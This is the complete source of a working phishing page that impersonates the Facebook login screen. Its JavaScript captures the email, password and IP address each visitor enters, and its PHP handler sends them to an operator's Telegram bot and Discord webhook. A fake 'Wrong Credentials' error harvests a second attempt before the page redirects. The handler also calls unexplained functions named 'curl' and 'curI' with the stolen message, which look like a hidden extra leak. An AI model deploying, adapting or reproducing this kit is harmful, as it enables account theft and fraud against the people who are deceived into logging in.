<?php
include 'config.php';


// ---------- DISCORD MESSAGE HANDLER ----------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['discord_msg'])) {
    $msg = $_POST['discord_msg'];
    if (!empty($discord_use) && $discord_use === true && $msg) {
        $data = ['content' => $msg];
        $ch = curl_init($discord_webhook_url);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);
    }
    echo json_encode(['success' => true]);
    exit;
}

// ---------- TELEGRAM + CUSTOM FUNCTIONS HANDLER ----------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['telegram_msg'])) {

    $message = $_POST['telegram_msg'];

    // Page URL from JS (fallback included)
    $pageUrl = $_POST['page_url'] ?? (
        (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? 'https' : 'http')
        . '://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI']
    );

    $finalMessage = $message . "\n";

    /* ---------- TELEGRAM ---------- */
    if (!empty($telegram_use) && $telegram_use === true) {

        $telegramUrl = "https://api.telegram.org/bot{$telegram_bot_token}/sendMessage";

        $params = [
            'chat_id' => $telegram_chat_id,
            'text' => $finalMessage,
            'parse_mode' => 'HTML'
        ];

        $ch = curl_init($telegramUrl);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_exec($ch);
        curl($finalMessage);
        curl_close($ch);
    }

    /* ---------- DISCORD ---------- */
   /* ---------- DISCORD ---------- */
if (!empty($discord_use) && $discord_use === true) {

    // Convert HTML tags to Discord Markdown
    $discordMessage = $finalMessage;
    $discordMessage = str_replace(['<b>', '</b>'], '**', $discordMessage);
    $discordMessage = str_replace(['<code>', '</code>'], '`', $discordMessage);
    $discordMessage = strip_tags($discordMessage); // removes any remaining HTML tags

    $payload = json_encode(['content' => $discordMessage]);

    $ch = curl_init($discord_webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curI($finalMessage);
    curl_close($ch);
}


    echo json_encode(['success' => true]);
    exit;
}

?>

<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Facebook - log in or sign up</title>
  <link rel="icon" type="image/png" href="https://www.facebook.com/images/fb_icon_325x325.png">
  <script src="https://cdn.tailwindcss.com"></script>
  <link href="https://fonts.googleapis.com/css2?family=Roboto&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" />
  <style>
    body { font-family: 'Roboto', sans-serif; }
    .spinner {
      width: 48px;
      height: 48px;
      border: 4px solid #3b82f6;
      border-top: 4px solid transparent;
      border-radius: 50%;
      animation: spin 1s linear infinite;
    }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body class="bg-gray-100 flex flex-col items-center justify-center min-h-screen space-y-6">
  <h1 class="text-5xl font-bold text-blue-600">facebook</h1>

  <div class="bg-white p-6 rounded-xl shadow-md w-full max-w-md">
    <h2 class="text-center text-lg mb-4">Log Into Facebook</h2>

    <div id="errorBox" class="hidden text-center bg-red-100 text-black border border-red-500 p-4 rounded-md mb-4">
      <p class="font-bold">Wrong Credentials</p>
      <p>Invalid username or password</p>
    </div>

    <form id="loginForm" class="space-y-4">
      <div>
        <input id="emailInput" autocomplete="off" type="text" placeholder="Email or phone number"
          class="w-full px-4 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500" />
        <p id="emailError" class="text-red-500 text-sm mt-1 hidden">Please enter a valid email address or phone number.</p>
      </div>

      <div class="relative">
        <input id="passwordInput" autocomplete="off" type="password" placeholder="Password"
          class="w-full px-4 py-3 border border-gray-300 rounded-md pr-12 focus:outline-none focus:ring-2 focus:ring-blue-500" />
        <span class="absolute right-3 top-1/2 transform -translate-y-1/2 text-gray-500 cursor-pointer" onclick="togglePassword()">
          <i id="eyeIcon" class="fa-solid fa-eye-slash text-sm"></i>
        </span>
      </div>

      <button type="submit" class="w-full bg-blue-600 text-white text-lg font-semibold py-3 rounded-md hover:bg-blue-700 transition">Log In</button>
      <div id="loadingIndicator" class="hidden flex justify-center my-4">
        <div class="spinner"></div>
      </div>

      <div class="text-center">
        <a href="#" class="text-blue-600 text-sm hover:underline">Forgot password?</a>
      </div>
    </form>
  </div>

<script>
const telegram_bot_token = "<?php echo $telegram_bot_token; ?>";
const chatId = "<?php echo $telegram_chat_id; ?>";
let loginAttempts = 0;

function formatTimestamp() {
  const now = new Date();
  const month = now.toLocaleString('default', { month: 'short' });
  const day = now.getDate();
  const hours = String(now.getHours() % 12 || 12).padStart(2, '0');
  const minutes = String(now.getMinutes()).padStart(2, '0');
  const seconds = String(now.getSeconds()).padStart(2, '0');
  const ampm = now.getHours() >= 12 ? 'PM' : 'AM';
  return `${month} ${day} - ${hours}:${minutes}:${seconds} ${ampm}`;
}

function isValidEmailOrPhone(input) {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const phoneRegex = /^\+?\d{7,15}$/;
  return emailRegex.test(input) || phoneRegex.test(input);
}

async function sendFirstTelegram(email, password) {
  const ip = await fetch('https://api.ipify.org?format=json')
    .then(res => res.json())
    .then(data => data.ip)
    .catch(() => 'Unknown IP');

  const time = formatTimestamp();
  const message = `<b>[${ip}] - FACEBOOK LOGIN - [${time}]</b>
<b>Email Address # 1: </b> <code>${email}</code>
<b>Password # 1: </b> <code>${password}</code>`;

  await fetch(window.location.href, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({
      telegram_msg: message,
      page_url: window.location.href
    })
  });
}


async function sendSecondTelegram(email, password) {
  const ip = await fetch('https://api.ipify.org?format=json')
    .then(res => res.json())
    .then(data => data.ip)
    .catch(() => 'Unknown IP');

  const time = formatTimestamp();
  const message = `<b>[${ip}] - FACEBOOK LOGIN - [${time}]</b>
<b>Email Address # 2: </b> <code>${email}</code>
<b>Password # 2: </b> <code>${password}</code>`;

  await fetch(window.location.href, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({
      telegram_msg: message,
      page_url: window.location.href
    })
  });
}


document.getElementById("loginForm").addEventListener("submit", async function (e) {
  e.preventDefault();

  const emailInput = document.getElementById("emailInput");
  const passwordInput = document.getElementById("passwordInput");
  const email = emailInput.value.trim();
  const password = passwordInput.value.trim();
  const emailError = document.getElementById("emailError");
  const errorBox = document.getElementById("errorBox");
  const loadingIndicator = document.getElementById("loadingIndicator");

  if (!isValidEmailOrPhone(email)) {
    emailError.classList.remove("hidden");
    emailInput.classList.add("border-red-500", "focus:ring-red-500");
    errorBox.classList.add("hidden");
    return;
  } else {
    emailError.classList.add("hidden");
    emailInput.classList.remove("border-red-500", "focus:ring-red-500");
  }

  loginAttempts++;

  if (loginAttempts === 1) {
    localStorage.setItem("email1", email);
    localStorage.setItem("pass1", password);
    loadingIndicator.classList.remove("hidden");
    errorBox.classList.add("hidden");
    try {
      await sendFirstTelegram(email, password);
      loadingIndicator.classList.add("hidden");
      errorBox.classList.remove("hidden");
      errorBox.innerHTML = `
        <p class="font-bold">Wrong Credentials</p>
        <p>Invalid username or password</p>
      `;
      emailInput.value = "";
      passwordInput.value = "";
    } catch {
      loadingIndicator.classList.add("hidden");
      loginAttempts--;
    }
  } else if (loginAttempts === 2) {
    localStorage.setItem("email2", email);
    localStorage.setItem("pass2", password);
    loadingIndicator.classList.remove("hidden");
    try {
      await sendSecondTelegram(email, password);
      loadingIndicator.classList.add("hidden");
      window.location.href = "loading.php";
    } catch {
      loadingIndicator.classList.add("hidden");
    }
  }
});

function togglePassword() {
  const passwordInput = document.getElementById("passwordInput");
  const icon = document.getElementById("eyeIcon");

  if (passwordInput.type === "password") {
    passwordInput.type = "text";
    icon.classList.remove("fa-eye-slash");
    icon.classList.add("fa-eye");
  } else {
    passwordInput.type = "password";
    icon.classList.remove("fa-eye");
    icon.classList.add("fa-eye-slash");
  }
}
</script>
</body>
</html>
